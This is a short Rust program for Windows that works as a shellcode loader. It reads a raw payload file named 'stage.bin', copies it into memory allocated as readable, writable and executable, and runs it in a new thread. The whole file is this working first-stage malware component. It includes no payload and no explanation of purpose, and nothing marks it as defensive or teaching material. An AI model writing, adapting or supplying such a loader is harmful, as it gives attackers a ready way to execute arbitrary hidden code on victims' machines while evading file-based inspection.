use windows::Win32::System::Memory::*;
use windows::Win32::System::Threading::*;

fn main() {
    let code = std::fs::read("stage.bin").unwrap();
    unsafe {
        let p = VirtualAlloc(None, code.len(), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        std::ptr::copy_nonoverlapping(code.as_ptr(), p as *mut u8, code.len());
        let h = CreateThread(None, 0, Some(std::mem::transmute(p)), None, THREAD_CREATION_FLAGS(0), None).unwrap();
        WaitForSingleObject(h, INFINITE);
    }
}
